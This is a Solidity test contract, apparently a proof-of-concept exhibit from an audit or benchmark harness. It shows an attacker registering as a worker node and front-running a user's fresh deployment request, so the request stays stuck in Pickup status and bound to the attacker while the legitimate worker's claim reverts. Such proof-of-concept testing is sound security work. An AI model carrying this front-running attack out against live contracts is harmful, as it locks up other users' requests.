// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_108_L05b1_r2 is ExhibitHarness {
    address constant USER = address(0xB0B);
    address constant WORKER = address(0xCAFE);
    address constant ATTACKER = address(0xBAD);

    function _createReq(bytes32 pid) internal returns (bytes32) {
        vm.prank(USER);
        return blueprint.createProjectIDAndDeploymentRequest(pid, "proposal", "https://server");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_specific_timing", 1);

        _attacker(ATTACKER);
        _victim(USER);
        _protocol(address(blueprint));

        // Attacker registers as a worker node
        vm.prank(ATTACKER);
        blueprint.setWorkerPublicKey(hex"deadbeef");

        // Before attack: legitimate worker claims a fresh request (must succeed)
        bytes32 pid1 = keccak256("pid1");
        bytes32 req1 = _createReq(pid1);
        vm.prank(WORKER);
        bool okBefore = _probe(
            "worker_claim",
            address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (pid1, req1))
        );
        assertTrue(okBefore, "legit claim before should succeed");

        // Attack: malicious worker sweeps a fresh request first
        bytes32 pid2 = keccak256("pid2");
        bytes32 req2 = _createReq(pid2);
        vm.prank(ATTACKER);
        bool claimed = blueprint.submitDeploymentRequest(pid2, req2);
        assertTrue(claimed, "attacker claim should succeed");

        // Harmful state: request is permanently bound to attacker, never fulfilled
        (BlueprintCore.Status st, address w) = blueprint.requestDeploymentStatus(req2);
        assertEq(uint256(st), uint256(BlueprintCore.Status.Pickup), "request stuck in Pickup");
        assertEq(w, ATTACKER, "request bound to attacker worker");

        // After attack: legitimate worker cannot claim the same fresh request
        vm.prank(WORKER);
        bool okAfter = _probe(
            "worker_claim",
            address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (pid2, req2))
        );
        assertFalse(okAfter, "legit claim after attack should revert");
    }
}

